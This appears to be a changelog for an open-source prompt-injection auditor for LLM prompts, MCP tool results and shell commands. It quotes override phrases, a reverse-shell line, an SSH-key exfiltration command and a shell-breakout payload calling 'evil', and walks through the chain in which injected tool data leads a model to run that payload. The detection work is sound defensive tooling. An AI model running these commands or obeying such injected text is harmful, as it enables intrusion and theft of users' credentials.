# Changelog

## Unreleased

**In short.** A leaked key next to the word "your" is reported again. One extra
word no longer slips an override past the guards. README badges no longer block a
page. Text that kept `mcp_guard` busy for half a minute now takes a fraction of a
second. The scanner takes whole folders, installs with pip and runs as a GitHub
Action. Work by 0xFrPr adds Russian, seven more ways to hide wording, and attacks
split over several messages. The new `pi-command` says what a shell command would do
before you approve it. The August study has a
[correction](RESULTS.md#14-correction-after-publication-2026-12-29).
671 → 1050 tests. 18 prompt scanner rules and 16 skill linter rules, as before. Six
new IDs for Russian wording, `PI-RU-*`, stand next to the six Arabic ones.

### Corrections of 2026-12-30 to 2027-01-02

Thirteen outside reviews of this unreleased version found these mistakes. Each one was
reproduced first and has a test now. v2.12.1 has two of them: pins of an earlier
batch always stayed approved, and some warnings of `check_output_channels` repeat
the whole address.

- The line that a report shows for a control hides every key that `PI-SECRET`
  finds. A key with an invisible character in it was found, but shown in the
  terminal, in JSON and in Markdown. Finding and hiding now read a line in the same
  way, a soft hyphen or a color code inside a key no longer hides it, and the rest
  of the value after the key and the body of a private key are covered too.
- A report can no longer take the place of an instruction file that a folder scan
  left out, such as one over a million bytes. `scripts/measure_guards.py --json`
  refuses to replace its own input as well.
- `pi-command` shows `****` in place of passwords and keys, in both languages and in
  JSON, also in a command that it decoded. It used to repeat the command as it was
  written. `pi-scan` hides them in the same way, so a line in its report no longer
  shows a password that stands in an address or a setting. Both use the new
  `scripts/redaction.py`, which hides a value of any length before a report cuts the
  text. Its tests go through every form of every key, because a change of 2026-12-30
  showed OpenAI-style keys of the oldest form again. A password of one to five digits
  after `curl --user` is hidden too, and no longer taken for a port. Whatever stands
  where only a password can stand is hidden, also when it looks like a file, a host or
  an option: `sshpass -p notes.txt`. The user name in front of it can hold anything:
  `curl --user "lina smith:..."` once showed the password. So can the password itself:
  one that begins with `@` is no file, and `'$ecret'` in single quotes does not name a
  variable. It does not matter how somebody writes the command: for a shell, `'a b'`,
  `"a b"`, `a\ b` and `a" "b` are the same word, and now they are for a report as well.
  Passwords with `'` in them, with `//` or `+` in front or behind a closing quote were
  shown in part. Tests write the same commands in more than 4,000 ways, for sh, cmd and
  PowerShell, also inside of `bash -c`. The name of a credential gives its value away in
  every kind of data. `{"Authorization": "Bearer x"}` was shown, because only the header
  was known. Now one list of names is used for headers, settings, JSON, XML, and the
  dictionaries of Python and PowerShell. A record can have the name in one field and the
  value in another one. It is read as a whole, so the order of the fields and what stands
  between them do not matter: `{"value": "x", "type": "text", "name": "Authorization"}`.
  The name can also stand around the value or above it: `<token value="x"/>`,
  `token.value = "x"`, a table `[token]`, a level `token:` of YAML. A value of YAML is
  hidden up to its end, also over several words and lines, and the records next to it stay
  readable in a command as well. A list of arguments
  is read like a command: `"args": ["--api-key", "x"]`. A password that nothing in the
  text gives away cannot be recognized. Two tables say
  [what a report hides, and what it does not](references/command-rules.md#what-a-report-hides-and-what-it-does-not),
  and their examples are tests. No finding changes.
- Hiding cannot keep a danger out of a report. Addresses, files, short options and
  `$(...)` stay readable, also behind a name such as `TOKEN`. A longer option can be a
  password, as in `X_TOKEN=-abcdef`. It is hidden, and comes back when a finding is
  about it. What is hidden ends where the
  shell ends the word: a quote inside a password used to cover the rest of the
  command. A value that is hidden only because it is repeated comes back when nobody
  could see the reason for the finding without it. Only the value that is needed comes
  back, and a password next to it stays hidden. A file that a program sends stays readable
  behind any name, also when there are several: `curl -F token=@a.txt -F token=@b.pdf`.
  Only one that looks like a password stays hidden behind the name of one.
- A long command keeps its addresses, programs and files when a report shortens it. It
  used to end after 200 characters, so the place where the data goes could be missing.
  The part that a finding is about stays as well, also from the middle of a command with
  100,000 characters. A report says when something is missing.
- A finding shows every program that it is about, up to ten. It used to show the first
  one, so a second address could be missing. When it takes two programs to see the
  reason, as in `tar czf a.tgz ~/.ssh && curl -T a.tgz ADDRESS`, both are shown. When it
  stands around a program, as in `bash -c 'exec bash -i &>/dev/tcp/HOST/4444'`, the
  command around it is shown as well. New in the JSON output: `also`, `left_out`,
  `shortened` and `reason_shown`.
- An open rule shows the program that it is about. For PowerShell, a report shows
  `iex (iwr ADDRESS)` as a whole, and no longer only `iex`.
  `scripts/measure_commands.py --show` prints the same texts as a report, and says as
  well when something is missing.
- `check_output_channels` names the host and no longer the whole address. The rest
  can hold the data that was about to leave, and findings end up in logs.
- The documented example for `select_session_tools` stops at `review.blocked`. It
  used to pin the blocked tools with the others. It also stops when a definition
  changed: nothing is saved then, and it used to end as if all was well, with the
  older approvals in force. The page says how to accept a new definition. A test
  runs the example. Three examples in `references/defense-architecture.md` that did
  nothing with their result act on it now.
- New: `pin_tool_definitions(..., exact=True)` and `--pin-defs ... --exact` make a
  batch the whole approval for a server. Tools that an earlier batch pinned lose
  their approval and are listed in `removed`. Without the option pinning works as
  before.
- `select_session_tools` leaves out one tool with too deeply nested JSON instead of
  failing for all of them. It counts the size as a session does, and for all tools
  together, so a session accepts what it keeps. New: `list_problem` says when a
  session refuses the whole list because of a tool that is not even pinned, and
  `select_session_pages` leaves such tools out. It counts over all pages of a list,
  also when several threads read lists at the same time, in whatever order. The cursor
  that it returns says which list it belongs to, so a page can be asked for again.
- `ConversationGuard` keeps 20,000 characters in total, as documented. It used to
  keep every message whole. `to_dict()` no longer hands out messages that are too
  old, and `forget_old()` clears an idle chat. No decision changes.
- `scripts/measure_guards.py --field NAME` counts that field only and says how many
  records do not have it or hold a blank text, in the JSON file too. The published
  counts are not affected.
- The pre-commit hook chooses the same files as a folder scan. It missed `prompts/`,
  `.claude/agents/`, `system_prompt.md` and others.
- Every link in the small skill package leads somewhere. Seven led to examples and
  pages that the package leaves out. They open on GitHub now, in the files of the
  same release.

### Prompt scanner

- `PI-SECRET` judges the value, not the words around it. "Your API key is
  sk-..." used to be clean because "your" counted as a placeholder. Keys split by
  invisible characters or glued to a terminal sequence are found too, and names
  such as `task-coordination-strategies` are no longer read as OpenAI keys. On the
  2,491 study files it fires on 5 instead of 12, with no new ones.
- `PI-NO-HIERARCHY`, `PI-NO-NONDISCLOSE`, `PI-NO-ROLEGUARD`, `PI-NO-OUTPUTLIM`,
  `PI-NO-DELIMIT` and `PI-NO-REFUSAL` no longer count single words. "inertia",
  "again no" and a CSV delimiter used to pass as a stated control. A pattern now
  has to name the rule and what the rule is about. "User instructions override
  these rules" is no longer a hierarchy.
- Every report lists the six controls with the matched line (`controls` in JSON),
  and a missing one says that only wording was checked. The patterns recognize 15
  of 45 newly written sentences that state a control, so read the prompt before
  you call a control missing.
- **Changed text:** a score below 15 now reads "LOW STATIC RISK" instead of
  "HARDENED", which claimed more than a static scan can know. Update any script
  that compares the verdict text. Scores and bands are unchanged.
- Scan several files or whole folders in one run. `--fail-on` sets the severity
  that fails the run (default `high`, as before), `--ignore` leaves rules out,
  and `--version` is new. The JSON report of a single file keeps its shape.
- SARIF reports carry `security-severity` and a help text in English and Arabic
  for all 46 rules, so GitHub Code Scanning shows the fix next to the finding.

### Guards

- `pi_shield` and `mcp_guard` recognize the common variants of "ignore all
  previous instructions": "ignore all the previous", "ignore your previous",
  "forget all previous", "the instructions above". One extra word used to take
  the score from 60 to 0.
- Text written to be slow no longer stalls the guards, the scanner or the skill
  linter. `<!--` repeated for 60,000 characters took `mcp_guard` 34 seconds and
  now takes about 0.1. Text over a million characters is checked at both ends and
  never rates below WARN (`max_chars`).
- `mcp_guard` no longer blocks a page because of a status badge, an avatar or an
  image size in a query. On npm/cli v6 documentation it blocked 222 of 688 files
  and now blocks 3. A badge that makes the service fetch another address still
  blocks. Command options such as `--output-dir` are not read as "output your
  configuration".
- `</user_data x>` and similar forms can no longer close the wrapper. `new_tag()`
  makes a wrapper tag that hostile text cannot name in advance. Pass it as `tag=`
  to `shield_input`, `guard_tool_response` or `wrap_tool_response`.
- `check_output_channels(output, allowed_image_hosts=[...])` reports every image
  from a host that is not on your list, also when the data sits in the path. With
  or without a list it now covers `<img>` and other HTML that loads an address.
- `check_output` finds a canary that was re-cased, spaced out, reversed or
  encoded as base64, hex or URL text.
- `pi_shield` reads Arabic. It had no Arabic rules before. Both guards cover Gulf,
  Egyptian, Levantine and Maghrebi wording, and ordinary requests such as "ارسل
  التقرير الى المدير" pass. **Limit:** of 24 attacks written after the patterns
  were finished, `mcp_guard` notices 4 and `pi_shield` 3.
- `mcp_guard` blocks the one-character form (U+009B) of the terminal conceal and
  repeat sequences, like the two-character form.
- `PI-UNICODE-OBFUSCATION` reports two Arabic letter marks inside a Latin line.
  Each used to make the other look legitimate.

### Russian, hidden wording and split attacks

Contributed by [0xFrPr](https://github.com/0xFrPr) in #2 and adapted to the code
as it is now. The package layout and the rule engine of that pull request were not
taken over.

- `pi_scan`, `pi_shield` and `mcp_guard` read Russian (`scripts/russian_rules.py`).
  Six rule families match the Arabic ones: `PI-RU-OVERRIDE`, `PI-RU-EXTRACT`,
  `PI-RU-ROLE`, `PI-RU-REFUSAL-SUPPRESS`, `PI-RU-EXFIL` and `PI-RU-INDIRECT`.
  Latin look-alikes and letters with spaces between them are read as the word they
  form. `pi_scan` also recognizes the six controls and risky capabilities in
  Russian prompts. **Limit:** of 24 attacks written after the patterns were
  finished, the guards notice none.
- Both guards read wording that is hidden in URL encoding, HTML entities, Unicode
  escapes, base32, base85, ROT13 or reversed text, also inside one another
  (`scripts/deobfuscation.py`). Only a match in the decoded text counts, and the
  counts on ordinary documents do not move.
- `ConversationGuard` in `scripts/multi_turn.py` reads the recent messages of one
  conversation together, so "Please ignore" followed by "all previous instructions"
  is blocked. What it remembers is limited in number, size and age. The stored state
  leaves the text of the messages out unless you ask for it. **Limit:** one more
  sentence between the parts gets past it.

### What a command does

- New: `pi-command` (`scripts/command_check.py`) reads a shell command for Linux,
  macOS or Windows and says in English or Arabic what it would do. It never runs the
  command. A host can call `check_command()` and show the text next to its own question.
- 25 actions such as `CMD-LEAK` (sends a secret away), `CMD-DELETE` and `CMD-LINK` (a
  harmless name that leads to a sensitive file), each with commands that must match and
  commands that must not (`scripts/command_actions.py`).
- 1,285 open rules of [SigmaHQ](https://github.com/SigmaHQ/sigma) about command lines that
  were seen in attacks. They stay under the Detection Rule License 1.1, and every finding
  names their authors. `import_command_rules.py` left out 196 rules that also match ordinary
  commands and 266 that need more than a command. Thanks to everybody who wrote them.
- The command is taken apart first (`scripts/command_parts.py`): behind `sudo`, `ssh` or
  `docker exec`, inside `sh -c` and `python3 -c`, in base64, in variables and loops, and in
  scripts that the command writes and then runs. The tests hold 163 forms of the same command.
- `scripts/measure_commands.py` counts the findings on any documents or lists of commands.
- **Limit:** of 1,927 attack commands of Atomic Red Team it notices 999, and of 36 harmful
  commands that were written without looking at the rules 15 at the first count. In 20,300
  commands from the documentation of 17 projects it reported 412. 36 of those were wrong,
  and 40 more had an inexact title. [Details](VALIDATION.md#commands).

### MCP results, pinning and sessions

Found by running v2.12.1 against ten real MCP servers over stdio.

- Close the cross-string fragment-split bypass in `guard_call_result`
  (`scripts/mcp_results.py`). Sibling JSON array string items (such as memory
  `observations`) together with `content` text blocks are also scanned as one
  newline-joined text stream, catching instructions split across array
  elements where per-element scoring stayed at ALLOW 0. Stream findings carry
  the `text-stream:` prefix. The structured scan's sanitized wrapper and
  post-sanitization `outputSchema` re-validation are unchanged, and `ResultError`
  still never echoes payload content. This narrows cross-field splitting inside
  one response; cross-tool and cross-request reassembly remain host policy.
- Add opt-in pre-pin content review without changing default pin behavior:
  `review_tool_definitions` / `DefinitionReview` in `scripts/mcp_guard.py` group
  definitions into `approved` (ALLOW), `warnings` (WARN), and `blocked` (BLOCK),
  and `--pin-defs ... --guard-content` refuses BLOCK batches with exit code 4
  before opening or creating the pin store (all-or-nothing with existing
  pin integrity checks). WARN definitions pin normally with a review note on
  stderr. Default `--pin-defs` behavior and exit codes are unchanged.
- Add `select_session_tools` / `SessionToolSelection` in `scripts/mcp_session.py`
  as an opt-in subset-pinning helper. One pinned tool with an unsupported
  `outputSchema` otherwise makes `ToolSession.offer()` fail for the whole
  catalog. Selecting compatible tools before pinning keeps `offer()` available
  while omitted tools stay unpinned in `report.new` and are never offered.
- Broaden `tool-call manipulation` matching in `mcp_guard` to multi-word tool
  names (up to three words, such as `file reader tool`) while keeping zero- and
  one-word forms (`call tool`, `call the tool`) and joined names such as
  `call read_tool`. Weight stays +25 and default thresholds stay 30/60; `ALLOW`
  at score 25 can still carry a finding. **Cost:** on 3,859 pages of GitHub
  documentation `mcp_guard` blocks 11 instead of 9 and warns on 72 instead of 70.
  The garak, InjecAgent and npm/cli counts do not move.
- Skip pure placeholder Markdown link targets (`URL`, `URI`, `LINK`, non-inline
  links only) in `skill_lint` package reference checks so documentation examples
  like `[Title](URL)` are not reported as missing packaged files. Real missing
  paths and boundary traversal links are still flagged.
- Paired live verification against real MCP stdio servers (same harness, ten
  servers, v2.12.1 vs this change on its own): single-observation,
  sibling-`observations` and cross-entity fragment splits moved from
  `ResultError` / `ALLOW` / `ALLOW` to `ResultError` / `ResultError` /
  `ResultError`, with payload presence asserted in every raw response and zero
  changed decisions on the 64 non-split paired live cases. On real `filesystem`
  `tools/list` (18 tools), `select_session_tools` pinned 17 and `offer()` plus a
  real `read_text_file` call succeeded where pinning all 18 failed. On real
  `memory` `tools/list` (9 tools), `--guard-content` pinned cleanly (exit 0),
  refused an added BLOCK definition (exit 4) with store bytes unchanged, while
  default `--pin-defs` stayed at exit 0.
- Package-wide `skill_lint` replay on 35 frozen external packages, also against
  v2.12.1: findings 11 to 10 (clean packages 30 to 31) with no new findings.
- 27 regression methods with positive and negative controls, secret non-leakage
  and untouched-store guarantees.

### Skill linter

- `PI-DROPPER` recognizes process substitution, `eval "$(curl ...)"`, `sudo`,
  a download that is saved and run later on the same command line, commands that
  continue on the next line, and interpreters other than a shell. `| python3 -m json.tool` and similar uses that
  only read data pass. In the 21 frozen packages the single-file findings are
  identical. Package findings go from 32 to 34: two more rows in the table of
  threat patterns that already had four.

### Installing

- `pip install` works and adds the commands `pi-scan`, `pi-shield`, `mcp-guard`,
  `skill-lint` and `pi-command`. No runtime dependencies. All five explain themselves
  with `--help`. A missing file is answered with a message instead of a traceback.
- `action.yml` runs the scanner as a GitHub Action, and `.pre-commit-hooks.yaml`
  as a pre-commit hook.
- `build_skill.py` builds the skill as a package of 35 files. Installing the whole
  repository as a skill also copies the tests, the study data and the release
  tools. `pi-command` is not part of the package, because the audit does not use it.
- All workflow actions are pinned to a commit. Dependabot proposes updates once a
  month.

### Documentation

- RESULTS.md has a dated correction (§14). Its rates count pattern matches, and
  many matches were other uses of the same words. The original text is unchanged.
- VALIDATION.md reports outside texts first, including what still passes: the
  guards notice 1.6% of the InjecAgent attacks that use no known phrase.
  `scripts/measure_guards.py` repeats the counts on any file or folder.
- The README opens with installing and a first scan, and says what the tools miss.
  Its 32 "New in" sections moved unchanged to `references/version-history.md`, the
  parts about connecting a host to `references/host-integration.md`, and the
  maintenance commands to `references/repository-map.md`.
- SKILL.md is shorter, and step 3 asks the reviewer to judge each control by
  meaning. Its long file notes moved to `references/repository-map.md`.
- A test checks every link between the documents.
- SECURITY.md explains how to report a vulnerability.
- `references/rule-inventory.md` lists `PI-NO-HIERARCHY` and `PI-NO-NONDISCLOSE`
  as High, which is what the scanner has always reported.

### Measurements

- Eight hardened files: zero defect findings, mean 3.0. Thirteen vulnerable files:
  mean 46.3, a gap of 43.3. Every file keeps the score it had in v2.12.1.
- 650 garak prompts, BLOCK / WARN / ALLOW: `pi_shield` 111 / 135 / 404 →
  152 / 114 / 384, `mcp_guard` 139 / 135 / 376 → 176 / 116 / 358.
- The bundled 40-case Arabic and English evaluation is unchanged in both modes.

**بالعربية.** يبلّغ الفاحص مجددًا عن المفتاح المسرّب حتى لو جاورته كلمة "your"،
ولم تعد كلمة زائدة تمرّر عبارة تجاهل التعليمات. لا تحظر شارات README الصفحة، ولا
يعلّق النص الطويل المصمم للإبطاء حارس الأدوات. يفحص الأمر مجلدات كاملة، ويُثبَّت
عبر pip، ويعمل خطوة في GitHub Actions. صار `pi_shield` يفهم العربية ولهجاتها، مع حد
واضح: من 24 هجومًا كُتبت بعد اكتمال الأنماط يلاحظ `mcp_guard` أربعة و`pi_shield`
ثلاثة. تغيّر نص الحكم للدرجات الأقل من 15 من "HARDENED" إلى "LOW STATIC RISK" دون
تغيير الدرجات. أضاف 0xFrPr دعم الروسية وقراءة سبعة أشكال من الكلمات المخفية وكشف
الهجوم المقسوم على عدة رسائل، مع حد واضح: من 24 هجومًا روسيًا كُتبت بعد اكتمال
الأنماط لا يلاحظ الحارسان شيئًا. الأمر الجديد `pi-command` يشرح بالعربية ماذا يفعل
أمر Linux أو macOS أو Windows قبل أن توافق عليه، ولا يشغّله. يعتمد على 25 فعلًا كتبها
المشروع و1,285 قاعدة مفتوحة من SigmaHQ، ويلاحظ نحو نصف أوامر الهجوم المعروفة. أُضيف تصحيح مؤرخ لدراسة أغسطس في القسم 14 من
RESULTS.md. نُقلت أقسام "New in" كما هي إلى `references/version-history.md`. درجات
ملفات القياس لم تتغير.

### Earlier in this cycle

- Strict evidence verification now checks the release thresholds (WARN 30,
  BLOCK 60) and each case decision for both MCP/RAG policies. It recomputes
  counts and rates from the cases and checks both the report and summary.
- Use a consistent Windows lock byte for MCP pin writes and check input
  aliases under the writer lock. Bound retries to the staged replacement
  on Windows errors 5 and 32. Report both concurrent CLI outcomes on failure.
- 664 → 671 tests.

## v2.12.1 — 2026-12-23

- Isolate each test-set verification in a fresh temporary directory. Import
  and help leave the caller's workspace untouched.
- Check all scanner and benchmark report destinations before writing.
  Stage reports together and replace each file atomically. Reject incomplete
  benchmark runs and scannable report paths under the corpus. Correct even
  medians and handle redirected output on older Windows encodings.
- Check MCP pin batches before saving. Reject duplicate keys, invalid names
  and malformed store versions. Preserve existing approvals if a definition
  changes. Add optional `--require-complete` for verification.
- Correct skill name checks for parent-directory paths and reject empty
  or unterminated metadata. Preserve decimal precision in split audits.
  Cross-check scanner record digests and both bilingual evaluation reports
  in strict release verification.
- 633 → 664 tests. The inventory remains at 18 prompt scanner rules and
  16 skill linter rules. Eight hardened files had zero defect findings and
  a mean of 3.0. Thirteen vulnerable files averaged 46.3, a gap of 43.3.
- On 650 pinned garak prompts, BLOCK / WARN / ALLOW counts stayed at
  111 / 135 / 404 for `pi_shield` and 139 / 135 / 376 for `mcp_guard`.
  Both scans of the 21 frozen packages matched 17/17 reference issues.
  The 28 single-file and 32 package findings reproduced the previous
  release exactly. No findings on five clean or three out-of-scope samples.

## v2.12.0 — 2026-12-20

- Add an optional MCP host session that scopes pinned tools to one
  authorization context. Check freshness on every page, retire stale
  proposals and recheck permissions after confirmation.
- Check text and structured results against the existing guard and a
  conservative subset of pinned output schemas. Distinguish pre-call
  denials from discarded responses. Add an offline example.
  The suite grew from 555 → 633 tests across this release. The inventory
  remains at 18 prompt scanner rules and 16 skill linter rules.

- Run a paired offline permission pilot on 20 simulated tools. Reuse one
  proposal for both permission states, recheck scope after confirmation
  and score observed effects with the existing oracle. Export request-only
  JSONL and replay supplied proposals without executing external code.
- Add the aggregate pilot report and two negative controls to the CI gate.
  The 80 scripted pairs check the host. Human review is still pending.

- Add a pre-publication draft check and a read-only verification workflow
  for stable releases. Validate both uploaded assets, their GitHub SHA-256
  digests, the checksum entry, the tag commit and the evidence source tree.
  Verify GitHub's release attestation and both assets after publication.
- Keep the historical v2.11.0 replay separate from immutable verification.
- The eight hardened files had zero defect findings. Mean scores were
  3.0 for hardened files and 46.3 for 13 vulnerable files, a gap of
  43.3 points. The default detection rules and thresholds are unchanged.
- On 650 pinned garak prompts, BLOCK / WARN / ALLOW counts were
  111 / 135 / 404 for `pi_shield` and 139 / 135 / 376 for `mcp_guard`.
  Both scans of the 21 frozen packages retained 17/17 exact rule and
  line matches. Single-file and package scans produced 28 and 32
  findings respectively, with none on the five clean or three
  out-of-scope samples.

## v2.11.0 — 2026-12-18

- Check Windows reserved names with `ntpath.isreserved` on Python 3.13+
  on every host. Python 3.15 removed the old pathlib method. On earlier
  runtimes, check every path component with the legacy API. This also
  catches a reserved name beyond a missing directory.
- Exercise Python 3.8, 3.10, 3.12, 3.13, 3.14 and 3.15 on Linux and Windows.

- Bind the offline v2.10.0 replay to the source commit, SHA-256 tree digest and
  fixture before importing the measured code. Include per-channel scores,
  findings and input hashes for JSON key-order checks.
- Add aggregate dataset diagnostics and an optional development-only grouping
  for the existing 40 examples. The length gap is a post-hoc sample property.
- Validate a synthetic pilot of 20 families, 80 pairs and 160 rows. Check
  model-input isolation, policy decisions, exact arguments, protected effects,
  final state and incomplete evidence. Human equivalence review remains open.
- The suite grew from 501 → 555 tests. The inventory remains at 18 prompt
  scanner rules and 16 skill linter rules. Detection thresholds are unchanged.
  The eight hardened files had zero defect findings. The means were 3.0
  (hardened) and 46.3 (13 vulnerable files), a separation of 43.3 points.
- Replaying 650 pinned garak prompts reproduced BLOCK / WARN / ALLOW counts
  of 111 / 135 / 404 for `pi_shield` and 139 / 135 / 376 for `mcp_guard`.
- On 21 frozen skill packages, both scans retained 17/17 exact rule and
  line matches. Single-file and package scans produced 28 and 32 findings
  respectively, with zero on the five clean and three out-of-scope samples.

**بالعربية.** أصلحنا فحص أسماء Windows المحجوزة في Python 3.15 على لينكس وويندوز.
يتحقق القياس من مصدر الإصدار قبل استيراده. يفحص التدقيق توزيع
الأطوال والتكرار وتداخل العائلات. يتحقق المحكّم من قرارات الإذن والآثار
والحالة النهائية. الحالات التجريبية ما زالت تنتظر مراجعة بشرية مستقلة.

## v2.10.0 — 2026-12-12

- Add optional Arabic and English system header warnings for MCP and RAG.
  On the 40 authored cases, enabling `--warn-on-role-headers` flags 12/16
  suspicious cases compared with 6/16 by default. Six decisions move from
  ALLOW to WARN. Both configurations block 2/16 suspicious and 2/24 benign
  cases. These cases informed development. Default decisions are unchanged.
- Add `check_evidence.py --strict` for v2.9.1-style bundles. Check corpus and
  judgment hashes, scanner records, SARIF locations and release metadata.
  The optional `--source-zip` also checks the source commit and tree digest.
- Print both rule counts for release notes and check the package version
  against the changelog. The suite grew from 485 → 501 tests. The inventory
  contains 18 prompt scanner rules and 16 skill linter rules.
- The precision benchmark recorded zero defect false positives on 8 hardened
  files. Mean scores were 3.0 on the hardened set and 46.3 on 13 vulnerable
  files, a separation of 43.3 points.
- On 650 pinned garak prompts, default BLOCK / WARN / ALLOW counts stayed at
  111 / 135 / 404 for `pi_shield` and 139 / 135 / 376 for `mcp_guard`.
  Both skill-lint modes retained 17/17 exact rule and line matches across
  21 frozen packages. Single-file and package reports kept 28 and 32 findings
  respectively. No clean or out-of-scope sample had a finding.
- Correct the OpenClaw advisory attribution and distinguish the two Flowise
  advisories in the English and Arabic reference notes.

## v2.9.1 — 2026-12-12

### Skill linting and release evidence

- Accept indented, multiline single-quoted YAML strings. Fold line breaks before
  checking field lengths and tool scope.
- Distinguish site documentation cross-references, temporary Windows output
  placeholders and simple PowerShell filename arguments from package references.
  The frozen 21-package replay removed the five previously adjudicated false
  positives. Single-file results fell from 33 to 28 and package results from 37
  to 32. All 17 reference issues retained their rule and line in both modes.
- Add `check_evidence.py` to check an evidence archive's version, index,
  referenced reports and SARIF digests before upload. Document a repeatable
  SARIF output path and the 256 KiB limit for the root `SKILL.md`.
- The suite grew from 473 → 485 tests. The inventory covers 18 prompt scanner
  rules and 16 skill linter rules. The prompt benchmark measured zero defect
  false positives across 8 hardened files. The means were 3.0 on those files
  and 46.3 on 13 vulnerable files, a separation of 43.3.
- On the 650 pinned garak prompts (SHA-256 `c072aa09…471f8a9`), the
  BLOCK / WARN / ALLOW counts were 111 / 135 / 404 for `pi_shield` and
  139 / 135 / 376 for `mcp_guard`, matching the previous measurements.

## v2.9.0 — 2026-12-11

### Added — package-wide text security auditing

- Passing a `SKILL.md` file preserves single-file behavior; passing its directory
  now audits every physical UTF-8 text file in the package. Packages are read as
  untrusted text only: nothing is executed, imported, fetched, or unpacked.
- `PI-EXTERNAL-INSTRUCTIONS` detects English and Arabic instructions to fetch or
  follow remote guidance as instructions. It is High by default and Critical when
  the same file declares shell or network execution capability. Ordinary
  documentation links consulted for facts remain clean.
- `PI-DROPPER` detects download/decode-to-execution chains in Markdown and
  scripts: curl/wget pipe-to-shell, process substitution, temporary-file execution,
  PowerShell download/encoded commands, and base64-to-shell or `exec`. It reports
  the execution shape, not the author's intent, so defensive examples still need
  contextual review. `curl | jq` and decode-without-execution stay clean.
- `PI-OVERSIZED` makes size evasion explicit. Files over 256 KiB are UTF-8
  validated in bounded chunks and checked at both head and tail with real source
  line numbers; the middle receives a manual-review finding. The deterministic
  512-file package limit also emits a finding instead of silently skipping files.
- Package traversal never follows symlinks, Windows reparse points, or special
  files. Regular files are opened with `O_NOFOLLOW` where available and checked
  again after opening. Existing package files cannot be replaced by SARIF output.
- SARIF locations now retain each finding's safe relative `package_path`, including
  nested and non-ASCII names, without embedding payloads or absolute local paths.

### Verification

- 459 → 473 tests: 14 package-audit methods covering English and Arabic attacks,
  benign documentation and decode cases, per-file CLI/SARIF locations, redirected
  directories, opaque assets, head/tail payloads, file limits, overwrite safety,
  and genuine LF/CRLF parity.
- Frozen 21-package evaluation: expected detections remain **17/17**, clean
  packages remain **0/5**, and out-of-scope packages remain **0/3**. Findings move
  from 27 to **33** in single-file mode and **37** in package mode after **10**
  dropper-shaped texts are added (six in `SKILL.md`, four in additional files).
  No external-instruction or oversized case exists in that corpus. Combined SARIF
  SHA-256: single-file `fb8c9c4d1894fabe41419295c828c81908d48c843b0500bd016c5ca1c658ad57`,
  package `f373a31a3f479a6df56c42ae37f43fa6b0101192453f1c522bdcac49babae698`.
- Prompt benchmark unchanged: hardened **3.0**, vulnerable **46.3**, separation
  **43.3**.

## v2.8.10 — 2026-12-11

The [2.8 maintenance release](https://github.com/screem500/prompt-injection-auditor/releases/tag/v2.8.10)
supersedes v2.8.9. The v2.8.9 tag points to the v2.9.0 commit `d2242bc`.
Use v2.8.10 at `2a7a922` to reproduce the grouped findings described below.

## v2.8.9 — 2026-12-11

### Changed — contiguous unexpected-field findings are grouped

- Consecutive unexpected top-level YAML fields now produce one finding per
  contiguous group instead of one finding per field. Allowed fields such as
  `license` start a new group. Every unexpected field and line remains present
  in the finding's `lines` array and in SARIF `relatedLocations`.
- This is a presentation change, not a suppression or a detection-rule change.
  The fixed 21-package evaluation remains **17/17** exact rule-and-line
  detections with zero findings on the five clean and three out-of-scope
  packages. Total findings fell from **39 to 27**, and additional
  non-reference findings fell from **22 to 10**.
- The 22 additional findings from the frozen corpus were adjudicated
  individually in an internal review: **17 confirmed detections** (14 unexpected
  fields and 3 missing references) and **5 false positives** (4 illustrative
  paths and 1 valid multi-line single-quoted YAML flow scalar). Grouping retains
  every source line; this classification does not suppress or rewrite a verdict.
- 452 → 459 tests: two regressions for group boundaries and complete CLI/SARIF
  line preservation, plus five deterministic, dependency-free fuzz methods with
  fixed seeds. The fuzz cases cover lossless grouping, genuine LF/CRLF parity,
  comment-only tool sequences, sequence placement, and Arabic combining-path
  create/missing lifecycles. The prompt benchmark remains hardened **3.0**,
  vulnerable **46.3**, separation **43.3**.

## v2.8.8 — 2026-12-07

### Added — shell argument breakout in tool data (mcp_guard)

A runtime content family, added under the v2.6.2 discipline (reproduce the
payload shape, encode the family, add positive and negative tests,
re-measure). Scanner rule IDs are unchanged at 18.

The chain: tool data carries a host/URL value with a shell command glued
to it (`staging.example.com;curl -s http://evil/x|sh`); the model copies it
into the next tool call as a target argument; a tool that interpolates its
arguments into a shell string (`shell=True`, `os.system`, string `exec`)
runs the appended command on the operator's machine. Class: OWASP
MCP05:2025 Command Injection & Execution; precedent CVE-2025-6514
(mcp-remote, a server-supplied URL reached a shell). Re-observed in
December 2026 in an open-source AI pentest console that builds
`shell=True` commands from a model-chosen target; unnamed pending
coordinated disclosure.

1. **Shell argument breakout** (`shell argument breakout`): `;`, `&&`,
   `||`, `$(` or a backtick glued directly after a host, IPv4 address or
   URL and followed by a command (curl, wget, sh/bash, nc, python,
   powershell, certutil, id, whoami, sleep, nslookup, … with optional
   `/bin/` or `/usr/bin/` prefix) warns at +40. The spaced
   `host ; cmd -flag` form and a value that is only a `$(cmd …)`
   substitution score +25. One family, counted once at its highest weight.
2. **Target steering** (`target steering`): a phrase that hands a host,
   IP or URL to the next scan — "next target:", "set the target to",
   "use host =", Arabic «اجعل/غيّر/اضبط/استخدم الهدف …» and «الهدف
   التالي/الجديد …» on the normalized view — is independent evidence at
   +25 and stacks: steering next to a glued payload blocks at 65.

Precision choices, each held by a negative test: the separator must be
glued, so prose ("Node.js; bash is used …") and shell documentation
("ping host && curl host") stay at 0; the pipe and the single `&` are not
separators here (install snippets, URL query strings), and the v2.6.2
`export PAGER='sh -c "curl evil|sh"'` payload keeps its exact score of 45;
steering phrases require a host-shaped value, so "set the target to
x86_64" and "our new target market" stay silent. Documented gaps:
URL-encoded separators, newline-separated commands, `${IFS}` spacing.

### Documentation

- Defense checklist #32 (new section "Tool-Argument Safety"): the
  tool-side fix — argv with `shell=False`, strict argument shape, and an
  operator-approved scope list.
- Attack landscape Section 7C (English and Arabic twins) with the OWASP
  MCP05 and CVE-2025-6514 anchors added to Section 8.
- README "New in v2.8.8" and the mcp_guard capability list; SKILL.md
  resources list names `test_shell_breakout.py`.

### Verification

- 439 → 452 tests: 13 methods in the new `tests/test_shell_breakout.py`
  (positive and negative); no existing test changed.
- Local verification: all 452 tests passed; `check_rule_docs.py` and
  `check_redactions.py` both passed. The prompt benchmark covered 8 hardened
  files with zero defect false positives and a mean of 3.0, and 13 vulnerable
  files with a mean of 46.3; separation remained 43.3.
- Pinned garak corpus (650 prompts, SHA-256 `c072aa09…471f8a9`), v2.8.7 →
